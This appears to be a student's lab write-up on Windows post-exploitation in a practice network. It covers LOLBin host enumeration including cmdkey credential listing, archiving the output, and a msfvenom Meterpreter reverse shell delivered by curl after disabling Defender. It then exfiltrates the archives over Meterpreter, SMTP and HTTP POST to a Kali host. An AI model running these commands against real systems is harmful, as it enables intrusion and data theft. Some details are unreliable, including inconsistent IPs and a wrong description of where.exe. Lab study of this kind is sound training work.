# Goal 

---
- Use Living Off the Land Binaries (LOLBins) to enumerate host information and collect data
- Compress collected data using multiple Windows-native and third-party tools
- Establish a reverse shell and exfiltrate compressed archives via Meterpreter
- Decompress archives on the c2 server and verify data integrity
- Exfiltrate data using non-standard protocols (ICMP, DNS, SMTP) to evade detection
- Document each technique with screenshots and explain its value to an attacker

---
# Prerequisites 

1. Download the command-line version of 7-Zip to your Windows VM
2. Use the native Windows version of the tar command 
3. Read the documentation for PowerShell's Compress-Archive cmdlet
4. Read how to use makecab to create compressed files
5. Read how to decompress each of the compressed file types you create

---

# Task 1 


|#|Command|Description|
|--|--|--|
1 | `whoami /all` | Current user, groups, and privileges
2 | `tasklist /v` | Running processes
3 | `netstat -ano` | Open network sockets and connections
4 | `sc.exe query` | Running services
5 | `net user` | All local user accounts
6 | `net localgroup` | All local groups
7 | `net localgroup Administrators` | Users in the Administrators group
8 | `ipconfig /all` | Network configuration (IP, gateway, DNS)
9 | `netsh advfirewall firewall show rule name=all` | Firewall policies
10 | `arp -a` | ARP table
11 | `net session` | SMB sessions
12 | `systeminfo` | System information

---

Redirection Script for 
```
whoami /all > C:\temp\01_groups_and_privileges.txt
tasklist /v > C:\temp\02_running_processes.txt
netstat -ano > C:\temp\03_net_connections.txt
sc.exe query > C:\temp\04_running_services.txt
net user > C:\temp\05_local_users.txt
net localgroup > C:\temp\06_local_groups.txt
net localgroup Administrators > C:\temp\07_admins.txt
ipconfig /all > C:\temp\08_net_configurations.txt
netsh advfirewall firewall show rule name=all > C:\temp\09_firewall_policies.txt
arp -a > C:\temp\10_arp_table.txt
net session > C:\temp\11_smb_sessions.txt
systeminfo > C:\temp\12_system_info.txt

```
- Script from Jack Brooks 

After creating script in `C:\temp` and executing it here is what we are left with 

<img width="982" height="551" alt="image" src="https://github.com/user-attachments/assets/47bb3bb7-e2f1-4daa-93a9-8743ec51ed7c" />

---
### Command 1 Users Groups Privileges 
`whoami /all > C:\temp\01_groups_and_privileges.txt`

<img width="1085" height="598" alt="image" src="https://github.com/user-attachments/assets/e0b6ccde-0dfe-4fc2-a4b6-132a4a2b7529" />

<img width="763" height="237" alt="image" src="https://github.com/user-attachments/assets/f3ffcf76-b60b-46be-9c4a-4d4ac3ac23d1" />

---
### Command 2 Running processes 
`tasklist /v > C:\temp\02_running_processes.txt`

<img width="1097" height="813" alt="image" src="https://github.com/user-attachments/assets/ad43875e-7721-4db6-9246-f900d4f9a500" />

---
### Command 3 Net Connections 
`netstat -ano > C:\temp\03_net_connections.txt`

<img width="835" height="802" alt="image" src="https://github.com/user-attachments/assets/e7dc8771-6434-4efd-935e-bf2ab602c8fa" />

---
### Command 4 Running Services 
`sc.exe query > C:\temp\04_running_services.txt`

<img width="832" height="787" alt="image" src="https://github.com/user-attachments/assets/2ea5427e-27d3-49b8-98c0-b2331d95b5d0" />

---
### Command 5 All Local User Accounts 
`net user > C:\temp\05_local_users.txt`

<img width="838" height="247" alt="image" src="https://github.com/user-attachments/assets/8676555b-21af-4e79-b138-58465410edde" />

---
### Command 6 All Local Groups 
`net localgroup > C:\temp\06_local_groups.txt`

<img width="827" height="612" alt="image" src="https://github.com/user-attachments/assets/c8b9296e-aded-4861-a56d-0c06f78bf10d" />

---
### Command 7 Administrators Group 
`net localgroup Administrators > C:\temp\07_admins.txt`

<img width="963" height="291" alt="image" src="https://github.com/user-attachments/assets/54c99807-c87a-44ae-9287-7c57b610f595" />

---
### Command 8 Network Configuration (IP, Gateway, DNS) 
`ipconfig /all > C:\temp\08_net_configurations.txt`

<img width="735" height="548" alt="{5BE26A6A-71FB-413D-A8CD-9FB1ED9EFCB3}" src="https://github.com/user-attachments/assets/fc2bb5d7-30e4-4b4f-9257-c865999a1dc8" />

---
### Command 9 Firewall Policies 
`netsh advfirewall firewall show rule name=all > C:\temp\09_firewall_policies.txt`

<img width="660" height="626" alt="{A9A71F8D-B159-41D6-8343-C06C2E0908B0}" src="https://github.com/user-attachments/assets/41200059-9cfa-4a1a-9f53-7d24abc20492" />


---
### Command 10 ARP Table 
`arp -a > C:\temp\10_arp_table.txt`

<img width="488" height="579" alt="{360F2D38-ACA0-467B-9A87-320E5ADF5E79}" src="https://github.com/user-attachments/assets/979a18e6-0b48-45f3-81ee-db6c6fac1017" />

---
Command 11 SMB Sessions 
`net session > C:\temp\11_smb_sessions.txt`

<img width="303" height="129" alt="{0FA43CC2-E4C1-49D7-A0A0-E3DF5D17C465}" src="https://github.com/user-attachments/assets/d36ab070-5668-4b62-900d-26d51040c6fb" />

---
Command 12 Systeminformation 
`systeminfo > C:\temp\12_system_info.txt`

<img width="770" height="649" alt="{0F40E47A-C846-4277-AF31-F68952BAEC41}" src="https://github.com/user-attachments/assets/86e4095f-a3b0-41eb-b4e8-b9af7086c6a5" />

---
## Additional LOLBins 
1. LOLBins: nslookup.exe <br>

- Command: `nslookup websiite.com` <br>
- Description: This is a LOLBin that allows the threat actor find out DNS resolution information reveling DNS server that is being used <br> 
- Attackers use This can be sued by an attacker in order to find out the internal DNS server that is currently being used by there target <br>

2. LOLBins: schtasks <br>

- Command: `schtasks /query /fo LIST /v` <br>
- Description: This command gives full details on all scheduled tasks including there name who is running them and what permissions it is being triggered at as well as data and time and action. <br> 
- Attackers use: Scheduled tasks can be used for a multitude of things and they are often ran with elevated privileges in order to fulfil there tasks. The use of this LOLBins is that and attacker is able to look for a task that they can exploit in order for them to hijack it and then use it for privilege escalation or a persistence that can blend in with normal windows activity. <br>


3. LOLBins: cmdkey <br>

- Command: `cmdkey /list > C:\temp\13_cmdkey_credentials.txt 2>&1` <br>
- Description: This is a command that allows the attacker to pull stored windows credentials such as accounts and saved network information and passwords stored in windows credential manager <br> 
- Attackers use: This allows the attacker to find out cached credentials as well as machines or servers that they can then use in order to escalate there privilege or move laterally across the network without causing any alerts<br>

4. LOLBins: net.exe <br>

- Command: `net view /domain` <br>
- Description: this command lists other computers in the domain and other shared resources that they can access on a specific hosts <br> 
- Attackers use: This identifies machines that the attacker can try and attack or gain access to, It also gives them an idea of what SMB are on the machines in order for them to get potentially confidential information from <br>

5. LOLBins: where.exe <br>

- Command: `where.exe notepad` <br>
- Description: This is a simple but powerful LOLBins it looks for all text files that are currently on a system <br> 
- Attackers use: an attacker could use this in order to search for senative information such as passwords configs or keys <br>

---
### Compressing and archiving 
---
PreReq: Run `mkdir c:\temp\archives`
---
### 7-zip 
- Command `& "C:\Tools\7zip\x64\7za.exe" a -tzip C:\temp\archives\enum_out_7z.zip C:\temp\*.txt`

<img width="734" height="213" alt="{1374E857-805B-4957-A102-42589C7A767E}" src="https://github.com/user-attachments/assets/bf6d5fc7-7fd2-46cc-8b49-00c9fde8ab96" />
---
### Tar 
- Command `tar -czvf C:\temp\archives\enum_out.tar.gz -C C:\temp *.txt`

<img width="682" height="305" alt="{965530B8-97C2-40FE-8A28-0EB4B4B729D1}" src="https://github.com/user-attachments/assets/47c26812-81d0-4c0e-b999-a8ae1e1bbb67" />
 
---
### Compress-Archive 
- Command: `Compress-Archive -Path C:\temp\*.txt -DestinationPath C:\temp\archives\enum_out_pscompress.zip`

<img width="738" height="50" alt="{E41245A2-507A-4B7E-AB0B-AAB3AC1762EA}" src="https://github.com/user-attachments/assets/21ac1706-6ca6-415d-921b-93c2ef64947a" />

---
### makecab 
- Create a .ddf file to compress all the files together instead of doing each one individually:
```
; enum.ddf
.OPTION EXPLICIT
.Set CabinetNameTemplate=enum_output.cab
.Set DiskDirectoryTemplate=C:\temp\archives
.Set CompressionType=MSZIP
.Set Cabinet=on
.Set MaxDiskSize=0
C:\temp\01_groups_and_privileges.txt
C:\temp\02_running_processes.txt
C:\temp\03_net_connections.txt
C:\temp\04_running_services.txt
C:\temp\05_local_users.txt
C:\temp\06_local_groups.txt
C:\temp\07_admins.txt
C:\temp\08_net_configurations.txt
C:\temp\09_firewall_policies.txt
C:\temp\10_arp_table.txt
C:\temp\11_smb_sessions.txt
C:\temp\12_system_info.txt
```
- Once this is made save it as `enum.dd`
- Run `makecab /f C:\temp\enum.ddf
---
<img width="439" height="572" alt="{FE3F0382-5EA3-4536-B5A7-5545093FC80F}" src="https://github.com/user-attachments/assets/dadc73bb-0ad5-4222-84af-558324afbfa7" />
<img width="513" height="551" alt="{6A06647D-41D8-4F89-B3B6-B3558AF4CF65}" src="https://github.com/user-attachments/assets/324b5bbc-320d-4da9-b3eb-5d9d2663e3db" />

---
### All Archives 
<img width="677" height="211" alt="{8AE36DD1-A241-467E-8998-E8F64A4BF7CE}" src="https://github.com/user-attachments/assets/68d4b4fd-491c-4b0c-97d1-cf23d728e338" />

---
# Task 2 Exfiltration Via C2 Channel 
---
### Reverse Shell Setup 
---

1. Create a meterpreter payload for windows VM

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.41 LPORT=5555 -f exe > exfil.exe

# open a channel to curl through
python3 -m http.server 8000
```
- On windows Disable defender and curl the payload 
```
curl.exe http://10.0.17.41:8000/exfil.exe -o exfil.exe

Set-MpPreference -DisableRealtimeMonitoring $true
```

2. Start a listiner on Kali C2 Server 
```
# open msfvenom console with sudo
sudo msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.41
set LPORT 5555
set ExitOnSession false

exploit -j
```
<img width="782" height="490" alt="image" src="https://github.com/user-attachments/assets/828fb914-42ed-4865-acc4-f9d6c1716c73" />

3. Run the payload on window in order to start a session on Meterpreter 
```
.\exfil.exe 
```
Enter the new session on kali 
```
sessions -1 
sessions -i 1
```

<img width="792" height="205" alt="image" src="https://github.com/user-attachments/assets/401af217-523b-4af4-93bb-10440121e5ff" />

### Part B: File Exfiltration 
---
1. Use the following command in the session in order to download the archive from `C:\temp\`
```
# double backslashes because meterpreter interprets "\" as an escape character
download -r C:\\temp\\archives /home/champuser/Desktop/
```
<img width="780" height="328" alt="image" src="https://github.com/user-attachments/assets/66dcdfdd-f5ef-4210-93d3-a4b3af6fca17" />

2. Verify on another terminal on kali that the files transferred to your Kali server 
```
ls -la ~/Desktop/
```
Screenshot of extracted archives: 

<img width="766" height="212" alt="image" src="https://github.com/user-attachments/assets/b6e1fc31-e533-46b3-9147-12d8b3ffbe94" />
---
# Task 3 Archive Decompression and Verification 
---
### Prerequisite Downloads:
```
sudo apt install p7zip-full -y
sudo apt install cabextract -y
```

### Make destination folders: 
```
mkdir -p ~/Desktop/tar_output ~/Desktop/7z_output ~/Desktop/pscompress_output ~/Desktop/cab_output
```

### Decompress archives on Kali: 
```
cd ~/Desktop
unzip enum_out_7z.zip -d ~/Desktop/7z_output/
unzip enum_out_pscompress.zip -d ~/Desktop/pscompress_output/
cabextract enum_output.cab -d ~/Desktop/cab_output/
tar -xzvf enum_out.tar.gz -C ~/Desktop/tar_output/
```

### video showing decompression and intact files: 

# [Video](https://drive.google.com/file/d/1orW5cH5hrM0taaKWdVsNSAZqozPfUig_/view?usp=drive_link)

---
### Questions 

1. Which archive format produced the smallest file?
- 7z then cab tar and last regular zip 
Which compression tool was easiest to use?
Makecab was the hardest I think the easiest was regular 7zip

---

# Task 4 None standard protocol Execution

---
### SMTP 

- Attackers can use this as a way to exfiltrate data that has already been collected. It can also be used as an initial access point to drop malware or create persistence.

- Done on Kali 
```
sudo apt update 
sudo apt install python3-aiosmtpd -y
```

```
import asyncio
from aiosmtpd.controller import Controller
from email import message_from_bytes
import os

SAVE_DIR = "/home/champuser/Desktop/smtp_exfil/"
os.makedirs(SAVE_DIR, exist_ok=True)

class AttachmentHandler:
    async def handle_DATA(self, server, session, envelope):
        msg = message_from_bytes(envelope.content)
        for part in msg.walk():
            if part.get_content_disposition() == 'attachment':
                filename = part.get_filename()
                data = part.get_payload(decode=True)
                filepath = os.path.join(SAVE_DIR, filename)
                with open(filepath, 'wb') as f:
                    f.write(data)
                print(f"Saved: {filepath} ({len(data)} bytes)")
        return '250 OK'

controller = Controller(AttachmentHandler(), hostname='0.0.0.0', port=25)
controller.start()
print(f"SMTP server running, saving to {SAVE_DIR}")
input("Press Enter to stop...\n")
controller.stop()
```
then start the listener
```
python3 /home/champuser/Desktop/smtp_receiver.py
```
On Windows, send the attachments using Powershell's Send-MailMessage

```
Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\archives\enum_out.tar.gz","C:\temp\archives\enum_out_7z.zip","C:\temp\archives\enum_out_pscompress.zip","C:\temp\archives\enum_output.cab" -SmtpServer 10.0.17.39 -Port 25
```
---
# [Video](https://drive.google.com/file/d/1Ot4ss03479eeRJDwIJAKZ21vKR1G_k0D/view?usp=drive_link)
 
---
### HTTP 

Attackers use POST requests, these are built in to send data from one place to another usually a client to a server.  

- These are ways that we can exfiltrate across HTTP, I choose to work with upload server this is python based and uses windows PowerShell 

First on Kali we need to download and run our upload server:
```
sudo apt update && sudo apt install pipx -y
pipx install uploadserver
cd ~/Desktop
uploadserver 8080
```
On Windows POST the fiels using Powershell: 
```
curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out.tar.gz"
curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out_7z.zip"
curl.exe -X POST http://10.0.17.41:8080/upload -F "files=@C:\temp\archives\enum_out_pscompress.zip"
curl.exe -X POST http://10.0.17.39:8080/upload -F "files=@C:\temp\archives\enum_output.cab"
```

Then on our Kali box verify that all the files land in the proper directory where you launched uploadserver from (Desktop)

---

# [video](https://drive.google.com/file/d/1WOR4jzeDN2G3X3pWX0UopppXzUPLsSSR/view?usp=drive_link)